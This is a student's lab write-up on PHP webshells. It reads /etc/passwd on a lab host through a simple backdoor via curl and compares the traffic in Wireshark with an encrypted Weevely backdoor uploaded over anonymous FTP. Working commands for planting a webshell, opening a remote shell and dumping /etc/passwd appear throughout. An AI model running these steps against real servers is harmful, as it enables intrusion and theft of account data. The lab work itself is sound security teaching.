# Weevely
Webshells like simple-backdoor.php are effective but are not terribly stealthy. Basic IDS/IPS systems will be able to detect "shell-like" behavior by seeing content that looks like commands, prompts, and sensitive files like /etc/passwd.

### Wireshark Capture of Traditional Webshell
For the first part of the lab, we are going to target pippin with a traditional webshell (one without encryption or obfuscation) then capture a dump of /etc/passwd using Wireshark on our interface.
1. Open Wireshark to port 80
2. Dump /etc/passwd on 10.0.5.25: `curl http://10.0.5.25/upload/simple-backdoor.php?cmd=cat+/etc/passwd
3. On Wireshark, click one of the packets, click "Analyze" on the top bar, then go to "Follow" -> "TCP Stream"

![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/c9ecc823-4fa9-4cda-8507-5583e574b555)

### Using Weevely
Now we can look into Weevely and use this to create a session and do the same thing.
1. Generate a PHP backdoor with a password: `weevely generate password ./backdoor.php`
2. Login to the anonymous user on FTP and upload the php:
```
ftp anonymous@10.0.5.25
cd upload
lcd /home/champuser/SEC-335-01/Week8
put backdoor.php
```
3. Exit and enter the weevely session: `weevely http://10.0.5.25/upload/backdoor.php password`
4. Check who you are logged in as:
```
id
whoami
```

![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/cc2d607f-8527-4f5e-9dfb-1f788921b126)

5. Make another Wireshark capture on port 80
6. While in the weevely shell, dump /etc/passwd again: `cat /etc/passwd`
7. Now you can see the TCP stream again

![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/f616bb79-7891-4ca7-beb7-69d0316d621e)

# Reflection
### Issues
* I always have issues with making files if I don't use `sudo -i` and it's slowly driving me insane
* I did part of the lab out of order so I wound up using the simple backdoor after I already created the weevely backdoor
* It took me a while to figure out how to open a TCP stream, even though I could've just Googled it right off the bat

### What I Learned
In this lab, I learned how to:
* Look at TCP streams on Wireshark
* Set up weevely and use it to create a php backdoor
* Use a weevely session to dump /etc/passwd